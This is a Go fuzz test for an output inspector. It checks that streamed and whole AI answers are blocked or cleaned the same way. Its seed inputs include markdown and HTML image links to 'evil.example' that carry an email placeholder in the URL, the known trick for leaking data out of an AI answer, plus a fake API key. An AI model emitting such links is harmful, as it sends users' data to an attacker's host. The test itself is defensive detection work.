package detect

import (
	"fmt"
	"testing"
)

// FuzzOutputStreamEqualsWhole: an answer streamed in pieces of any size
// comes out exactly as the same answer inspected whole, with the same counts,
// or, when it is blocked, is blocked for the same types (eval/detection
// gates the same on generated answers).
func FuzzOutputStreamEqualsWhole(f *testing.F) {
	for _, s := range []string{
		"Here: ![chart](https://evil.example/a.png?d=[EMAIL_1]) and [docs](https://docs.example/x).",
		"Key sk-ant-api03-" + "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA" + "-AAAAAAAA end",
		"[ref]: https://evil.example/p.png\n\n![img][ref]\n",
		"<img src=\"https://evil.example/x.png\"> `![not](code)` [EMAIL_1]",
		"```\n![x](https://evil.example/in-code.png)\n```\n",
	} {
		f.Add(s, uint8(1), true, "remove")
		f.Add(s, uint8(7), false, "block")
	}
	f.Fuzz(func(t *testing.T, text string, step uint8, enforce bool, action string) {
		if action != "remove" && action != "block" && action != "alert" {
			action = "alert"
		}
		r := rules(action)
		r.Enforce = enforce
		whole := NewOutputInspector(r)
		want := whole.Text(text, false)
		in := NewOutputInspector(r)
		got := streamAll(in.NewStream(false), text, int(step%64)+1)
		if a, b := fmt.Sprint(in.Blocked), fmt.Sprint(whole.Blocked); a != b {
			t.Fatalf("pieces of %d: blocked %s, whole %s", int(step%64)+1, a, b)
		}
		if len(whole.Blocked) > 0 {
			return // the answer is refused: its text is not used (Text)
		}
		if got != want {
			t.Fatalf("pieces of %d: streamed %q, whole %q", int(step%64)+1, got, want)
		}
		if a, b := fmt.Sprint(in.Counts()), fmt.Sprint(whole.Counts()); a != b {
			t.Fatalf("counts %s, whole %s", a, b)
		}
	})
}
